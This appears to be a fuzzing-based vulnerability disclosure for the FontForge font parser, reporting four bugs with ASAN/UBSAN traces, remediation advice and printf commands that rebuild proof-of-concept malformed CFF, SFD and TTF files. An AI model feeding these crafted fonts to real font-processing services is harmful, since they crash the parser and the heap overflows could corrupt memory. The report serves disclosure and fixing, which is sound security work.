# fontforge

**Reproduced from**: oss-fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-122, CWE-400, CWE-190
**Upstream report**: [#5878](https://github.com/fontforge/fontforge/issues/5878), [#5879](https://github.com/fontforge/fontforge/issues/5879), [#5880](https://github.com/fontforge/fontforge/issues/5880), [#5881](https://github.com/fontforge/fontforge/issues/5881)
**Evidence type**: ASAN, UBSAN

---


## Finding 1: Heap-buffer-overflow write in FontForge readcfffontnames (CFF String INDEX parsing)

- **Severity**: high
- **CWE**: CWE-122
- **Sanitizer**: AddressSanitizer
- **Location**: `fontforge/parsettf.c:2748 in readcfffontnames (called from readcffglyphs parsettf.c:3956, _CFFParse parsettf.c:6388)`

**Root cause.** readcfffontnames() parses the CFF String INDEX: it allocates a buffer with names[i] = malloc(offsets[i+1]-offsets[i]+1) based on the INDEX-declared offset delta and then unconditionally writes bytes returned by getc(ttf) into it. When a malformed CFF makes the String INDEX count/offsets inconsistent with the following data, the number of bytes actually written exceeds the allocated buffer, producing a 1-byte heap-buffer-overflow write (ASAN: 1-byte region allocated, 1 byte written past the end). The function is reached while _CFFParse reads the string index of a CFF font, so the input is fully attacker-controlled.

**Impact.** A single maliciously crafted CFF / OpenType-CFF font file is enough to trigger the heap out-of-bounds write. Under ASAN/UBSAN builds the process aborts immediately (DoS); in release builds the write can corrupt an adjacent heap object or allocator metadata, causing crashes or data corruption, and has potential for code execution with careful heap grooming (off-by-one byte/NUL overwrite). Every entry point that parses font files (font-conversion services, design tools, Python fontforge.open()) is affected.

**Remediation.** Validate that the delta offsets[i+1]-offsets[i] matches the remaining file size before writing; bail out with NULL/error when the INDEX-declared length is abnormal (zero delta, larger than the remaining data, or wrapping) instead of continuing to write; also check getc() for EOF and abort parsing. Prefer allocating after a fixed-length read, and cap 'count'.

**Reproduction.**

- PoC file: `replay_in/fo_014_id (orig: id:000014,sig:06,...)`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==478==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x7bbf28be0531 at pc 0x5580fcf63ee0 bp 0x7ffe6ead4fb0 sp 0x7ffe6ead4fa8
WRITE of size 1 at 0x7bbf28be0531 thread T0
    #0 0x5580fcf63edf in readcfffontnames /src/fontforge-src/fontforge/parsettf.c:2748:15
    #1 0x5580fcf58bf9 in readcffglyphs /src/fontforge-src/fontforge/parsettf.c:3956:15
    #2 0x5580fcf57d39 in _CFFParse /src/fontforge-src/fontforge/parsettf.c:6388:11
    #3 0x5580fc59a795 in _ReadSplineFont /src/fontforge-src/fontforge/splinefont.c:1122:11
    #4 0x5580fc451a10 in LLVMFuzzerTestOneInput /work/harness.c:53:22
    #5 0x5580fd2fcbe9 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7

0x7bbf28be0531 is located 0 bytes after 1-byte region [0x7bbf28be0530,0x7bbf28be0531)
allocated by thread T0 here:
    #0 0x5580fc40dbf4 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x5580fcf63213 in readcfffontnames /src/fontforge-src/fontforge/parsettf.c:2746:17
SUMMARY: AddressSanitizer: heap-buffer-overflow /src/fontforge-src/fontforge/parsettf.c:2748:15 in readcfffontnames
==478==ABORTING
```

**Reproducer command.**

```bash
# environment requirement: fontforge_readsplinefont_fuzzer already built (see below)
# build: FontForge 2025.10.09 + AFL++ 4.34a, CFLAGS="-fsanitize=address,undefined -fno-sanitize-recover=all",
#   cmake -DBUILD_SHARED_LIBS=OFF -DENABLE_GUI=OFF ... builds libfontforge.a,
#   compile harness.c with afl-clang-fast (entry LLVMFuzzerTestOneInput) and link libAFLDriver.a,
#   the full build script is in the build_script field of build_report.json.
#
# 1) rebuild the POC from the content embedded in this report:
printf '\x01\x00\x04\x01\x00\x01\x01\x01\x05\x54\x65\x73\x74\x00\x01\x01\x25\x21\x0e\x00\x0e\x00\x00\x00\x00' > poc_cff_fontnames.bin
# 2) reproduce the crash (ASAN heap-buffer-overflow):
ASAN_OPTIONS=detect_leaks=0 ./fontforge_readsplinefont_fuzzer poc_cff_fontnames.bin
# expected: exit code 1 (ASAN ABORT), stack top readcfffontnames parsettf.c:2748
```

---

## Finding 2: Heap-buffer-overflow write in FontForge readcffset (CFF charset parsing)

- **Severity**: high
- **CWE**: CWE-122
- **Sanitizer**: AddressSanitizer
- **Location**: `fontforge/parsettf.c:3531 in readcffset (called from readcffglyphs parsettf.c:3966, _CFFParse parsettf.c:6388)`

**Root cause.** When parsing a CFF charset, readcffset() uses dict->charset = malloc(len*sizeof(uint16_t)) followed immediately by dict->charset[0] = 0 when the charset is not one of the predefined formats (charsetoff not in 0/1/2). When a malformed CFF makes the glyph count len evaluate to 0, malloc(0) actually returns a 1-byte region and the subsequent 2-byte uint16_t write overruns it by 1 byte (ASAN: 1-byte region allocated, WRITE of size 2). len is derived from CFF charset/glyph-count fields, so it is fully input-controlled.

**Impact.** Same class as vuln-1: a malicious CFF/OpenType-CFF font triggers a 2-byte heap out-of-bounds write (1 byte past the allocation; the written value is fixed 0x0000). Deterministic crash under sanitizers (DoS); in release builds it can corrupt adjacent heap chunk metadata (notably zeroing the low size byte of the next chunk), making it a heap-corruption primitive with potential code-execution escalation. Affects all FontForge font-parsing use cases.

**Remediation.** Validate len >= 1 (or cap it to a sane maximum, e.g. 65535) before malloc; if len==0 skip the charset[0] write or return an error; add an overflow check for len*sizeof(uint16_t).

**Reproduction.**

- PoC file: `replay_in/fo_029_id (orig: id:000029,sig:06,...)`
- Exit code: `134`

```
Running LLVMFuzzerInitialize ...
continue...
No argument to operator
No argument to operator
No argument to operator
No argument to operator
Bad subroutine INDEX in cff font.
=================================================================
==524==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x7b95e34e04f0 at pc 0x561e906ea7e2 bp 0x7fff42f04790 sp 0x7fff42f04788
WRITE of size 2 at 0x7b95e34e04f0 thread T0
    #0 0x561e906ea7e1 in readcffset /src/fontforge-src/fontforge/parsettf.c:3531:19
    #1 0x561e906b21de in readcffglyphs /src/fontforge-src/fontforge/parsettf.c:3966:2
    #2 0x561e906b0d39 in _CFFParse /src/fontforge-src/fontforge/parsettf.c:6388:11
    #3 0x561e8fcf3795 in _ReadSplineFont /src/fontforge-src/fontforge/splinefont.c:1122:11
    #4 0x561e8fbaaa10 in LLVMFuzzerTestOneInput /work/harness.c:53:22
    #5 0x561e90a55be9 in ExecuteFilesOnyByOne /src/aflplusplus/utils/aflpp_driver/aflpp_driver.c:267:7

0x7b95e34e04f1 is located 0 bytes after 1-byte region [0x7b95e34e04f0,0x7b95e34e04f1)
allocated by thread T0 here:
    #0 0x561e8fb66bf4 in malloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:67:3
    #1 0x561e906e7efa in readcffset /src/fontforge-src/fontforge/parsettf.c:3530:18
SUMMARY: AddressSanitizer: heap-buffer-overflow /src/fontforge-src/fontforge/parsettf.c:3531:19 in readcffset
==524==ABORTING
```

**Reproducer command.**

```bash
# build requirements same as vuln-1 (FontForge + AFL++ 4.34a + ASAN/UBSAN).
# 1) rebuild the POC from the content embedded in this report:
printf '\x01\x00\x04\x0b\x00\x01\x01\x01\x05\x54\x65\x73\x74\x00\x01\x01\x01\x0a\xdd\x0f\x00\x00\x00' > poc_cff_set.bin
# 2) reproduce the crash (ASAN heap-buffer-overflow):
ASAN_OPTIONS=detect_leaks=0 ./fontforge_readsplinefont_fuzzer poc_cff_set.bin
# expected: exit code 1 (ASAN ABORT), stack top readcffset parsettf.c:3531
```

---

## Finding 3: Unbounded SFD LayerCount causes ~49 GB allocation in FontForge SFD parser (resource-exhaustion DoS)

- **Severity**: medium
- **CWE**: CWE-400
- **Sanitizer**: AddressSanitizer (out-of-memory)
- **Location**: `fontforge/sfd.cpp:7961 in SFD_GetFontMetaData (called from SFD_GetFont sfd.cpp:8476, SFD_Read sfd.cpp:9059)`

**Root cause.** When SFD_GetFontMetaData() parses the 'LayerCount:' keyword of an SFD text, it assigns the integer directly to sf->layer_cnt and executes sf->layers = realloc(sf->layers, sf->layer_cnt*sizeof(LayerInfo)). Setting LayerCount to 2147483647 (INT_MAX) makes INT_MAX*sizeof(LayerInfo) overflow to ~49 GB (0xbffffffe8 bytes); the realloc then tries to allocate a huge amount of memory and ASAN aborts the process with out-of-memory. SFD is a plain-text format, so this is fully attacker-controlled.

**Impact.** A malicious SFD font can exhaust memory and terminate the parsing process (DoS). A single tiny 82-byte file can take down memory-constrained services (font-conversion APIs, batch tools). This is a classic CWE-400 resource-exhaustion issue driven by an unbounded allocation based on unvalidated input.

**Remediation.** Cap layer_cnt to a sane maximum (e.g. 256/1024) and reject larger values; check layer_cnt*sizeof(LayerInfo) with __builtin_mul_overflow; check realloc for NULL.

**Reproduction.**

- PoC file: `seeds/seed_017_sfd_layercount_huge.bin (orig: verify/crashes_clean/crash_13.bin)`
- Exit code: `1`

```
Running LLVMFuzzerInitialize ...
continue...
=================================================================
==580851==ERROR: AddressSanitizer: out of memory: allocator is trying to allocate 0xbffffffe8 bytes
    #0 0x557c1095afdc in realloc /src/llvm-project/compiler-rt/lib/asan/asan_malloc_linux.cpp:81:3
    #1 0x557c109eb785 in SFD_GetFontMetaData /src/fontforge-src/fontforge/sfd.cpp:7961:32
    #2 0x557c10a3b688 in SFD_GetFont(_IO_FILE*, splinefont*, char*, int, char*, float) /src/fontforge-src/fontforge/sfd.cpp:8476:21
    #3 0x557c10a0b8e6 in SFD_Read(char*, _IO_FILE*, int) /src/fontforge-src/fontforge/sfd.cpp:9059:7
    #4 0x557c10ae7c9e in _ReadSplineFont /src/fontforge-src/fontforge/splinefont.c:1137:11
    #5 0x557c1099ea10 in LLVMFuzzerTestOneInput /work/harness.c:53:22

==580851==HINT: if you don't care about these errors you may set allocator_may_return_null=1
SUMMARY: AddressSanitizer: out-of-memory /src/fontforge-src/fontforge/sfd.cpp:7961:32 in SFD_GetFontMetaData
==580851==ABORTING
```

**Reproducer command.**

```bash
# build requirements same as vuln-1.
# 1) rebuild the POC (SFD text):
printf 'SplineFontDB: 3.0\nFontName: Test\nLayerCount: 2147483647\nLayer: 0 0 "F" 1\nEndChars\n' > poc_sfd_layer.bin
# 2) reproduce (ASAN out-of-memory, ~49GB allocation attempt):
ASAN_OPTIONS=detect_leaks=0 ./fontforge_readsplinefont_fuzzer poc_sfd_layer.bin
# expected: exit code 1 (ASAN OOM ABORT), stack top SFD_GetFontMetaData sfd.cpp:7961
```

---

## Finding 4: Undefined behavior (signed left-shift overflow) in FontForge TTF/CFF/WOFF parsing paths leads to SIGILL crash

- **Severity**: low
- **CWE**: CWE-190
- **Sanitizer**: UndefinedBehaviorSanitizer (trap via -fno-sanitize-recover=all)
- **Location**: `fontforge/mem.c:90 in getlong (also parsettf.c readdate/readcffglyphs paths)`

**Root cause.** In getlong() (mem.c:90), return (ch1<<24)|(ch2<<16)|(ch3<<8)|ch4; uses int-typed ch1/ch2/ch3; when the read byte is >= 0x80 the signed left shift overflows (e.g. 0xff<<24 shifts a 1 into the sign bit), which is undefined behavior. UBSAN (-fsanitize=shift) with -fno-sanitize-recover=all calls __builtin_trap() and dies with SIGILL. The same class of arithmetic UB occurs in the CFF parsing path (readcffglyphs/readcffthing) and the readdate timestamp conversion, and was hit extensively by AFL (39 crashes; 30 have getlong at the top of the stack).

**Impact.** Malformed TTF/WOFF/CFF fonts can deterministically crash the parsing process with SIGILL (illegal instruction, exit 132), giving a denial of service. Note: the crash is caused by the UBSAN trap; in release builds without sanitizers the left shift merely produces a wrong value (no actual illegal instruction is executed), usually leading to a parse failure returning NULL, so the real-world impact is lower than the memory-corruption class.

**Remediation.** Change getlong's byte assembly to unsigned arithmetic: uint32_t val = ((uint32_t)ch1<<24)|((uint32_t)ch2<<16)|((uint32_t)ch3<<8)|(uint32_t)ch4; apply the same fix across the library for similar signed shifts; in readdate, date[i]>>16 on negative values is implementation-defined — use unsigned arithmetic or a bias instead.

**Reproduction.**

- PoC file: `replay_in/afl_00_id (orig: id:000000,sig:04,...)`
- Exit code: `132`

```
Running LLVMFuzzerInitialize ...
continue...
Illegal instruction (SIGILL / UBSAN trap, exit code 132)
(gdb) Program received signal SIGILL, Illegal instruction.
#0  0x0000557d2005f4f8 in getlong ()
#1  0x0000557d2017ebf5 in readttf ()
#2  0x0000557d201789fa in _SFReadTTF ()
#3  0x0000557d1f7e887e in _ReadSplineFont ()
#4  0x0000557d1f6a2a11 in LLVMFuzzerTestOneInput ()
#5  0x0000557d2054dbea in ExecuteFilesOnyByOne ()
```

**Reproducer command.**

```bash
# build requirements same as vuln-1.
# 1) rebuild the POC (TTF header UB):
printf '\x00\x01\x00\x00\xff\xfe\xdf\x00\x00\x00\x00\x00\xff\xe8\xdf\x00\x00' > poc_getlong_ub.bin
# 2) reproduce (SIGILL / UBSAN trap):
ASAN_OPTIONS=detect_leaks=0 ./fontforge_readsplinefont_fuzzer poc_getlong_ub.bin
# expected: exit code 132 (SIGILL), gdb stack top getlong (mem.c:90 signed left shift)
```

---
